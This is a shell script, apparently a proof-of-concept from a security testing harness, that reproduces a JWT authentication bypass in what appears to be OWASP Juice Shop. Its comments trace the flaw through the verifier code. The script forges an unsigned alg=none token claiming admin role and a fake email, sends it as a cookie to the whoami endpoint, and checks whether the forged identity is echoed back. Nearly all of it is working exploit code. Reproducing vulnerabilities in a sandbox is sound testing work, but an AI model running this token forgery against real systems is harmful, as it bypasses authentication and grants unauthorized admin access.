#!/bin/sh
# E006 — Forja de JWT aceita por GET /rest/user/whoami (routes/currentUser.ts:12-15).
# O verificador nao restringe o algoritmo: lib/insecurity.ts:28 chama jws.verify
# (node_modules/jws/index.js:95-101) que deriva `alg` do cabecalho do proprio token
# e delega a jwa (node_modules/jwa/index.js:72-76), que trata alg="none" como valido
# quando a assinatura e vazia. O middleware global updateAuthenticatedUsers
# (lib/insecurity.ts:40-51, via jsonwebtoken->jws.verify) aceita o mesmo token forjado
# e o guarda em authenticatedUsers.tokenMap; whoami devolve a identidade forjada.
#
# Forja um token SEM chave e SEM assinatura (alg=none) com role=admin e um email que
# nunca existiu, e o envia no cookie `token`. Prova de bypass de autenticacao: whoami
# ecoa role=admin / email forjado para uma sessao que nunca foi autenticada.
#
# exit 0 = vuln reproduzida (whoami ecoa identidade admin forjada)
# exit 3 = ataque chegou mas a defesa resistiu (campos vazios / token rejeitado)
# exit 2 = falha de preparacao
set -u

BASE="${SANDBOX_BASE_URL:?SANDBOX_BASE_URL ausente}"

# base64url sem padding (busybox base64 no runner).
b64url() { printf '%s' "$1" | base64 | tr '+/' '-_' | tr -d '=\n'; }

HEADER='{"alg":"none","typ":"JWT"}'
# Identidade forjada: id/email que nao foram semeados; role elevado a admin.
PAYLOAD='{"data":{"id":9999,"email":"forged@attacker.test","role":"admin"},"iat":1700000000}'

TOKEN="$(b64url "$HEADER").$(b64url "$PAYLOAD")."

echo "== Requisicao de ataque =="
echo "GET ${BASE}/rest/user/whoami"
echo "Cookie: token=${TOKEN}"
echo

RESP="$(curl -s -m 60 --cookie "token=${TOKEN}" "${BASE}/rest/user/whoami")" \
  || { echo "curl falhou"; exit 2; }

echo "== Resposta =="
echo "${RESP}"
echo

ROLE="$(printf '%s' "${RESP}" | jq -r '.user.role // empty' 2>/dev/null)"
EMAIL="$(printf '%s' "${RESP}" | jq -r '.user.email // empty' 2>/dev/null)"
ID="$(printf '%s' "${RESP}" | jq -r '.user.id // empty' 2>/dev/null)"

if [ "${ROLE}" = "admin" ] && [ "${EMAIL}" = "forged@attacker.test" ] && [ "${ID}" = "9999" ]; then
  echo "== VULNERAVEL =="
  echo "Token forjado (alg=none, sem assinatura) aceito como sessao autenticada."
  echo "whoami ecoa identidade admin forjada: id=${ID} email=${EMAIL} role=${ROLE}"
  exit 0
fi

echo "== Defesa resistiu (identidade forjada nao refletida) =="
exit 3
